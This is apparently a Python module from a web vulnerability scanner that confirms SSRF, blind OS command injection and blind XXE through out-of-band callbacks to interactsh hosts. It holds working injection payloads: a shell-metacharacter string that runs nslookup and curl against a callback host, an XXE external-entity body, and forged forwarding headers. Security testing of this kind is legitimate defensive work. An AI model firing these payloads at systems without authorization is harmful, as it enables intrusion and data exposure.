"""Out-of-band checks: inject payloads that call back to a unique interactsh host, then correlate real DNS/HTTP
interactions to the exact injection point. Confirms SSRF, blind OS command injection and blind XXE with zero
false positives (a finding needs a real callback). Off unless oob is set."""
from __future__ import annotations

import re
import time
from urllib.parse import quote

from ....config import env_str
from ..interactsh import DEFAULT_SERVERS, Interactsh
from ..scan import Scan, check, interleave
from .injection import send, xml_root

SSRF_PARAM = re.compile(r"(?i)(?:^|[_-])(?:url|uri|link|callback|next|dest|destination|host|webhook|image|img|feed|xml|"
                        r"target|redirect|return|continue|proxy|fetch|load|site|domain|path|data|file|src|source|"
                        r"resource|document|doc|avatar|upload|remote|endpoint|server|origin|location|page)s?$")
SSRF_HEADERS = ("X-Forwarded-Host", "Forwarded", "X-Forwarded-For")
POLL_TRIES = 6
POLL_INTERVAL = 5


def command_payloads(base: str, host: str) -> str:
    """One value carrying several shell metacharacter break-outs, each running nslookup/curl against the host."""
    return (f"{base};nslookup {host}|nslookup {host}&nslookup {host}"
            f"`nslookup {host}`$(curl http://{host}/)")


def xxe_body(root: str, fields: dict, target: str, host: str) -> str:
    dtd = f'<!DOCTYPE {root} [<!ENTITY xxe SYSTEM "http://{host}/">]>'
    inner = "".join(f"<{k}>{'&xxe;' if k == target else v}</{k}>" for k, v in fields.items())
    return f'<?xml version="1.0" encoding="UTF-8"?>{dtd}<{root}>{inner}</{root}>'


def servers(s: Scan) -> list[str]:
    one = (s.p.get("oob_server") or env_str("MORPHEUS_OOB_SERVER")).strip()
    return [one] if one else list(DEFAULT_SERVERS)


def _sleep(s: Scan, seconds: int) -> None:
    end = time.monotonic() + seconds
    while time.monotonic() < end:
        s.ctx.check_stop()
        time.sleep(min(1.0, end - time.monotonic()))


@check("ssrf", "os_command", "xxe")
def oob(s: Scan) -> None:
    # ssrf and os_command are owned here; xxe is only upgraded on a confirmed callback (its default is set by injection.xxe).
    owned = ("ssrf", "os_command")
    if not s.p.get("oob"):
        s.na(owned, "out-of-band checks disabled")
        return
    import requests

    session = requests.Session()
    session.trust_env = False
    client = Interactsh(session, servers(s), env_str("MORPHEUS_OOB_TOKEN"))
    if not client.register():
        s.na(owned, "no interactsh server reachable")
        return
    s.ctx.log(f"  {s.root}: out-of-band via {client.server}")
    where: dict[str, tuple[str, str]] = {}

    def mint(chk: str, label: str) -> str:
        host, suffix = client.new_host()
        where[suffix] = (chk, label)
        return host

    budget = s.p["max_params"] or 30
    done: set[tuple] = set()
    # Spend the budget across SSRF-prone and request-body points, so discovered API endpoints are reached.
    def prio(p: dict) -> int:
        if any(SSRF_PARAM.search(n) for n in p["names"]):
            return 0
        if p.get("raw") or p.get("json"):
            return 1
        return 2
    for pt in interleave(s.points, prio):
        for name in pt["names"]:
            if budget <= 0 or (pt["method"], pt["url"], name) in done:
                continue
            done.add((pt["method"], pt["url"], name))
            budget -= 1
            label = f"{pt['method']} {pt['url']} [{name}]"
            base = str(pt["fields"].get(name, "") or "1")
            send(s, pt, {name: command_payloads(quote(base, safe=""), mint("os_command", label))})
            if SSRF_PARAM.search(name):
                send(s, pt, {name: quote(f"http://{mint('ssrf', label)}/", safe="")})
    for f in s.xml_forms[:3]:
        root = next((r for r in (xml_root(c) for c in f.get("inline", [])) if r), None) or "root"
        fields = f["fields"]
        target = next(iter(fields), None)
        if not target:
            continue
        host = mint("xxe", f["url"])
        s.c.request("POST", f["url"], headers={"Content-Type": "application/xml"},
                    data=xxe_body(root, fields, target, host))
    for url in [p.final_url.split("#")[0] for p, _ in s.html_pages()[:1]] or [s.origin]:
        host = mint("ssrf", f"header {url}")
        s.c.get(url, headers={h: host for h in SSRF_HEADERS})
    if not where:
        s.na(owned, "no injection point for out-of-band probes")
        return

    found: dict[str, str] = {}
    classes = set(c for c, _ in where.values())
    for _ in range(POLL_TRIES):
        _sleep(s, POLL_INTERVAL)
        for it in client.poll():
            hit = where.get(it.suffix)
            if hit and hit[0] not in found:
                found[hit[0]] = f"{it.protocol.upper()} callback from {it.remote} to {hit[1]}"
        if found.keys() >= classes:
            break
    summaries = {"ssrf": "A parameter or header drives a server-side request to an attacker host (SSRF).",
                 "os_command": "A parameter triggers an out-of-band interaction through shell metacharacters (blind OS "
                               "command injection).",
                 "xxe": "An XML endpoint resolves an external entity to an attacker host (confirmed blind XXE)."}

    def report(chk: str, override: bool = False) -> None:
        label = next((lbl for suf, (c, lbl) in where.items() if c == chk), s.root)
        if override:
            s.results.pop(chk, None)
        s.put(chk, "fail", s.root, summaries[chk], [("Interaction", found[chk]), ("Injection point", label),
              ("Server", client.server)])

    for chk in owned:
        if chk in found:
            report(chk)
        else:
            s.put(chk, "na", s.root, f"no interaction (polled {POLL_TRIES * POLL_INTERVAL}s via {client.server})")
    if "xxe" in found:
        report("xxe", override=True)
